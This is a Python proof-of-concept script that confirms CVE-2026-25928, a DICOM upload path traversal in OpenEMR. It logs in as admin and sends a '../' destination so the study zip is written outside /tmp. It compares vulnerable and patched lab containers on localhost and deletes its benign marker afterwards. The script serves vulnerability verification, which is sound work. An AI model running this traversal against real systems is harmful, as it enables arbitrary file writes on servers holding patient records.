#!/usr/bin/env python3
"""CVE-2026-25928 confirmed PoC: OpenEMR DICOM study upload zip path traversal (arbitrary file write).

Sink: controllers/C_Document.class.php::upload_action_process() -> zip_dicom_folder():
    $study_name = $_POST['destination'] . ".zip";
    $study_name = preg_replace('/\\s+/', '_', $study_name);   // whitespace only - NO path stripping
    $zip_name   = $GLOBALS['temporary_files_dir'] . "/" . $study_name;
    $zip->open($zip_name, ZipArchive::CREATE | ZipArchive::OVERWRITE);
temporary_files_dir resolves to sys_get_temp_dir() = /tmp. A 'destination' containing ../
escapes the export/temp dir and the DICOM study zip is written to an attacker-chosen path.

The 8.0.0.0 fix adds `$study_name = basename($study_name);`, collapsing the traversal so the
zip stays inside /tmp.

Read/confirm discipline for a WRITE bug (no destructive module):
  1. verify the out-of-dir marker path is ABSENT (clean start),
  2. drive the real upload code path with a BENIGN marker file + a ../ destination,
  3. verify the zip LANDED outside the temp dir (traversal proven),
  4. DELETE the marker and verify ZERO residue.
Benign payload only; localhost only.

Usage: AMENDER_PASSWORD=pass python3 synth_cve_2026_25928.py
"""
import os, sys, subprocess, requests
requests.packages.urllib3.disable_warnings()

PW = os.environ.get("AMENDER_PASSWORD", "pass")
PID = 1001
MARKER = "AMNDR25928_PWNED"
# target OUTSIDE the /tmp export dir. destination has no .zip (code appends it).
DEST = f"../var/tmp/{MARKER}"
OUT_ZIP = f"/var/tmp/{MARKER}.zip"          # where a vulnerable build writes it
TEMP_ZIP = f"/tmp/{MARKER}.zip"             # where a patched build (basename) writes it
TEMP_DCM = "/tmp/marker25928.dcm"           # move_uploaded_file artifact inside temp dir

TARGETS = {
    8081: ("VULN 7.0.4.0", "openemr-lab-704-openemr-1"),
    8085: ("PATCHED 8.0.0.0", "openemr-800src-app"),
}

def cexec(container, argv):
    return subprocess.run(["docker", "exec", container] + argv,
                          capture_output=True, text=True, timeout=30)

def exists(container, path):
    return cexec(container, ["test", "-f", path]).returncode == 0

def cleanup(container):
    for p in (OUT_ZIP, TEMP_ZIP, TEMP_DCM):
        cexec(container, ["rm", "-f", p])

def login(base):
    s = requests.Session()
    s.get(f"{base}/interface/login/login.php?site=default", timeout=30, verify=False)
    r = s.post(f"{base}/interface/main/main_screen.php?auth=login&site=default",
               data={"new_login_session_management": "1", "authProvider": "Default",
                     "authUser": "admin", "clearPass": PW, "languageChoice": "1"},
               allow_redirects=False, timeout=30, verify=False)
    return s if "token_main" in r.headers.get("Location", "") else None

def run(port):
    tag, container = TARGETS[port]
    base = f"http://127.0.0.1:{port}"
    cleanup(container)  # ensure clean start
    pre = exists(container, OUT_ZIP)
    s = login(base)
    if not s:
        return {"tag": tag, "skip": "admin login failed"}
    url = (f"{base}/controller.php?document&upload"
           f"&patient_id={PID}&parent_id=1&process=true")
    files = {"dicom_folder[]": ("marker25928.dcm", b"AMNDR-25928 benign marker\n", "application/dicom")}
    data = {"process": "true", "category_id": "1", "destination": DEST, "patient_id": str(PID)}
    try:
        s.post(url, files=files, data=data, timeout=60, verify=False)
    except Exception as e:
        pass  # response body irrelevant; we probe the filesystem
    landed_out = exists(container, OUT_ZIP)     # escaped /tmp -> /var/tmp
    landed_in = exists(container, TEMP_ZIP)     # stayed in /tmp (basename-patched)
    listing = ""
    if landed_out:
        listing = cexec(container, ["sh", "-lc", f"unzip -l {OUT_ZIP} 2>/dev/null | tail -5"]).stdout.strip()
    cleanup(container)
    residue = exists(container, OUT_ZIP) or exists(container, TEMP_ZIP) or exists(container, TEMP_DCM)
    return {"tag": tag, "pre_absent": not pre, "escaped_tmp": landed_out,
            "stayed_in_tmp": landed_in, "zip_listing": listing, "zero_residue": not residue}

if __name__ == "__main__":
    print(f"[*] CVE-2026-25928 DICOM zip path traversal -> writing marker outside {('/tmp')} export dir\n")
    vuln_confirmed = False
    for port in (8081, 8085):
        r = run(port)
        print(f"[{r['tag']} :{port}]")
        if r.get("skip"):
            print(f"   SKIP: {r['skip']}"); continue
        print(f"   clean start (marker absent): {r['pre_absent']}")
        print(f"   zip escaped /tmp -> {OUT_ZIP}: {r['escaped_tmp']}")
        print(f"   zip stayed in /tmp (basename-patched): {r['stayed_in_tmp']}")
        if r['zip_listing']:
            print(f"   zip contents:\n     " + r['zip_listing'].replace(chr(10), chr(10) + "     "))
        print(f"   zero residue after delete: {r['zero_residue']}")
        if r['escaped_tmp'] and r['zero_residue']:
            print(f"   => TRAVERSAL CONFIRMED (arbitrary file write outside export dir)")
            if port == 8081:
                vuln_confirmed = True
        elif r['stayed_in_tmp'] and not r['escaped_tmp']:
            print(f"   => patched: basename() kept the zip inside the export dir")
        print()
    sys.exit(0 if vuln_confirmed else 2)
